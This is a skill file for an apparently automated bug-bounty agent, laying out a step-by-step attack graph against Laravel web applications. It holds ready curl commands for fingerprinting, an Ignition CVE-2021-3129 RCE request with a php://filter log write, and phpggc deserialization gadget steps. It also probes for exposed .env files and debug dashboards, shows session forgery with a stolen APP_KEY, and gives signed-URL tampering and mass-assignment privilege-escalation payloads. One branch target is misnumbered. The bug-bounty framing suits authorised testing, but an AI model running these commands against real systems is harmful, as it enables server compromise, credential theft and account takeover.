---
name: hunt-laravel
description: Hunt Laravel specific vulnerabilities — Debug mode leakage (APP_DEBUG=true exposes full stack trace + env vars), Laravel Telescope/Horizon dashboard unauthorized access, Ignition RCE (CVE-2021-3129), Signed URL manipulation, Queue Worker abuse, mass assignment via Eloquent, deserialization via cookies, .env file exposure. Use when target runs Laravel (PHP) — detected via X-Powered-By, Laravel session cookies, or /storage/ paths.
sources: hackerone_public, cve_database
report_count: 14
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "laravel_session cookie in Set-Cookie header"
  - "X-Powered-By: PHP with Laravel/Illuminate in error pages"
  - "Whoops or Ignition error page on 404/500"
  - "/storage/, /public/, /vendor/laravel paths returning non-404"
  - "csrf-token meta tag with Laravel patterns"
requires:
  - "target runs Laravel (PHP framework)"
skip_if:
  - "confirmed non-PHP stack"
related_skills:
  hunt-rce: "Ignition RCE (CVE-2021-3129) + cookie deserialization via phpggc"
  hunt-source-leak: ".env exposure with APP_KEY"
  hunt-auth-bypass: "session forgery via leaked APP_KEY"
  hunt-api-misconfig: "mass assignment via Eloquent $fillable/$guarded"

## CONTEXT

- APP_DEBUG=true in production = instant RCE if Ignition present (CVE-2021-3129)
- .env exposure leaks APP_KEY → decrypt all encrypted cookies → forge session → ATO for any user
- Telescope/Horizon dashboards expose full request logs, DB queries, env vars, failed job payloads
- CVE-2024-52301: register_argc_argv=On → query ?--env=local overrides APP_ENV over HTTP
- Mass assignment via Eloquent is common — $guarded=[] or missing $fillable

## GRAPH

### 1. FINGERPRINT
type: detect
action: "Confirm Laravel and version indicators"
run: |
  curl -sI "https://$TARGET/" | grep -i "laravel_session\|x-powered-by.*php"
  curl -s "https://$TARGET/definitely-does-not-exist-xyz" | grep -i "laravel\|Whoops\|Ignition\|symfony"
  for path in /storage /public /resources /vendor/laravel /.env /artisan; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
    [ "$STATUS" != "404" ] && echo "$path: $STATUS"
  done
pass: "Laravel indicators found" → 2. DEBUG_MODE_CHECK
fail: "no Laravel signals" → 12. NOT_VULNERABLE

### 2. DEBUG_MODE_CHECK
type: probe
action: "Check if debug mode is enabled (Whoops/Ignition error page)"
run: |
  curl -s "https://$TARGET/nonexistent" | grep -i "Whoops\|APP_DEBUG\|Ignition"
  curl -s "https://$TARGET/_ignition/health-check" | head -5
pass: "Whoops/Ignition visible → debug mode ON" → 3. IGNITION_RCE
fail: "no debug page" → 4. TELESCOPE_HORIZON

### 3. IGNITION_RCE
type: probe
action: "Test CVE-2021-3129 — Ignition RCE via log file manipulation (Laravel < 8.4.2)"
run: |
  curl -s -X POST "https://$TARGET/_ignition/execute-solution" \
    -H "Content-Type: application/json" \
    -d '{
      "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
      "parameters": {
        "variableName": "x",
        "viewFile": "php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"
      }
    }'
  # Full exploit: git clone https://github.com/ambionics/laravel-ignition-rce
  # php exploit.php https://$TARGET "id"
pass: "execute-solution endpoint responds (not 404) → Ignition RCE candidate" → 11. WRITE_FINDING_RCE
fail: "404 or blocked" → 4. TELESCOPE_HORIZON
note: "Requires debug mode + writable storage/logs + Laravel < 8.4.2"

### 4. TELESCOPE_HORIZON
type: probe
action: "Check for exposed Telescope and Horizon dashboards (request logs, env vars, failed jobs)"
run: |
  for path in /telescope /telescope/requests /telescope/api /telescope/api/requests \
    /telescope/api/commands /telescope/api/redis /telescope/api/environment \
    /horizon /horizon/api/stats /horizon/api/jobs/failed; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
    [ "$STATUS" = "200" ] && echo "[+] ACCESSIBLE: $TARGET$path"
  done
pass: "Telescope or Horizon returns 200 with data" → 11. WRITE_FINDING_DASHBOARD
fail: "all 401/403/404" → 5. ENV_EXPOSURE

### 5. ENV_EXPOSURE
type: probe
action: "Check for .env file exposure (APP_KEY, DB_PASSWORD, secrets)"
run: |
  for f in .env .env.production .env.backup .env.local; do
    curl -s "https://$TARGET/$f" | grep -i "APP_KEY\|DB_PASSWORD\|SECRET\|KEY" && echo "[+] $f EXPOSED"
  done
  curl -s "https://$TARGET/storage/logs/laravel.log" | tail -100 | grep -i "exception\|error\|key\|password"
pass: "APP_KEY or other secrets found in .env" → 6. SESSION_FORGERY
fail: "no env/log exposure" → 7. ENV_OVERRIDE

### 6. SESSION_FORGERY
type: extract
action: "With APP_KEY, forge session cookies for ATO or trigger deserialization RCE"
run: |
  # APP_KEY → decrypt all Laravel encrypted cookies → forge session → ATO
  # For deserialization RCE: php phpggc Laravel/RCE5 system 'id' | base64
  # Sign the cookie with laravel_cookie_forge.py --key "$APP_KEY" --payload "PHPGGC_PAYLOAD"
evidence: "forged session cookie accepted, returns another user's profile; or RCE via phpggc gadget"
→ 11. WRITE_FINDING_APPKEY

### 7. ENV_OVERRIDE
type: probe
action: "Test CVE-2024-52301 — query ?--env=local overrides APP_ENV when register_argc_argv=On"
run: |
  curl -s "https://$TARGET/?--env=local" | grep -i "Whoops\|debug\|Ignition"
  curl -s "https://$TARGET/login?--env=testing" | grep -i "debug\|testing"
pass: "debug page appears or different env behavior" → 2. DEBUG_MODE_CHECK
fail: "no change" → 8. SIGNED_URL_TEST
note: "Fixed in 11.31.0 / 10.48.23 / 9.52.17"

### 8. SIGNED_URL_TEST
type: probe
action: "Test signed URL manipulation — modify params, strip signature, add extra params"
run: |
  # Find signed URLs (contain ?signature= param)
  # Test: modify a non-signature parameter → should fail
  # Test: remove signature entirely
  # Test: add extra parameters (&extra=malicious)
  SIGNED_URL="https://$TARGET/unsubscribe?user=123&email=test@test.com&signature=VALID_SIG"
  curl -s "${SIGNED_URL/user=123/user=999}"
  curl -s "${SIGNED_URL/&signature=VALID_SIG/}"
  curl -s "${SIGNED_URL}&extra=malicious"
pass: "modified request accepted → signature bypass" → 11. WRITE_FINDING_SIGNED
fail: "properly rejected" → 9. MASS_ASSIGNMENT

### 9. MASS_ASSIGNMENT
type: probe
action: "Test mass assignment via Eloquent — add is_admin, role, verified to profile/register requests"
run: |
  curl -s -X POST "https://$TARGET/api/profile" \
    -H "Cookie: laravel_session=$SESSION_COOKIE" \
    -H "Content-Type: application/json" \
    -d '{"name": "Test", "email": "test@test.com", "is_admin": true, "role": "admin"}'
  curl -s -X POST "https://$TARGET/api/register" \
    -H "Content-Type: application/json" \
    -d '{"name": "Test", "email": "test@new.com", "password": "test123", "verified": true, "admin": 1}'
pass: "extra fields accepted → check if role/admin actually changed" → 11. WRITE_FINDING_MASS
fail: "extra fields ignored or rejected" → 10. NOT_VULNERABLE

### 10. NOT_VULNERABLE
type: report
severity: none
action: "No Laravel-specific vulns found. Record tested surface in brain."

### 11. WRITE_FINDING_RCE
type: report
severity: Critical
title: "Laravel Ignition RCE (CVE-2021-3129) — {endpoint}"
evidence:
  - "/_ignition/execute-solution endpoint reachable"
  - "command output returned or OOB callback received"

### 11. WRITE_FINDING_DASHBOARD
type: report
severity: High
title: "Laravel Telescope/Horizon Dashboard Exposed — {path}"
evidence:
  - "dashboard returns 200 with request logs / env vars / failed job payloads"
  - "API keys, DB queries, or tokens visible in response"

### 11. WRITE_FINDING_APPKEY
type: report
severity: Critical
title: "Laravel APP_KEY Exposed — Session Forgery / Deserialization RCE"
evidence:
  - "APP_KEY value from .env file"
  - "forged session cookie accepted OR phpggc RCE output"

### 11. WRITE_FINDING_SIGNED
type: report
severity: Medium-High
title: "Laravel Signed URL Bypass — {endpoint}"
evidence:
  - "modified parameter accepted without valid signature"
  - "unauthorized action performed (e.g., unsubscribe any user)"

### 11. WRITE_FINDING_MASS
type: report
severity: Critical
title: "Laravel Mass Assignment — Privilege Escalation via {endpoint}"
evidence:
  - "is_admin/role field accepted and account now has elevated privileges"
  - "confirmed via /api/me showing changed role"

## PAYLOADS

### env_paths
context: "Common .env and config exposure paths"
values: |
  /.env
  /.env.production
  /.env.backup
  /.env.local
  /storage/logs/laravel.log
  /.env.example

### mass_assignment_fields
context: "Common Eloquent mass-assignment escalation fields"
values: |
  is_admin, admin, role, verified, email_verified, email_verified_at
  permissions, type, user_type, account_type, tier, plan
  balance, credits, org_id, tenant_id

## VALIDATION

Before reporting, answer:
1. **What can the attacker DO?** RCE output, forged session accepted, admin role set, dashboard data read.
2. **What does the victim LOSE?** Server compromise (RCE), credentials/tokens (dashboard), account control (mass assignment/session forgery).
3. **Can it be reproduced in 10 minutes?** Single curl command per finding. For RCE: link the exploit tool and gadget chain.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Ignition RCE (CVE-2021-3129) | hunt-rce | Critical RCE on Laravel < 8.4.2 |
| Telescope with API keys/tokens | credential theft | High — API key reuse for further access |
| Horizon with failed job payloads | PII/token exfil | High — auth tokens in job data |
| .env with APP_KEY | session forgery → ATO | Critical — forge any user's session |
| .env with APP_KEY | cookie deserialization → RCE | Critical — phpggc gadget chain |
| Signed URL bypass | unauthorized actions | Medium-High — unsubscribe/delete any user |
| Mass assignment is_admin=true | privilege escalation | Critical — instant admin |

## REFERENCES

- CVE-2021-3129: Ignition RCE via log file manipulation — APP_DEBUG + writable storage + Laravel < 8.4.2
- CVE-2024-52301: register_argc_argv query arg overrides APP_ENV — fixed 11.31.0/10.48.23/9.52.17
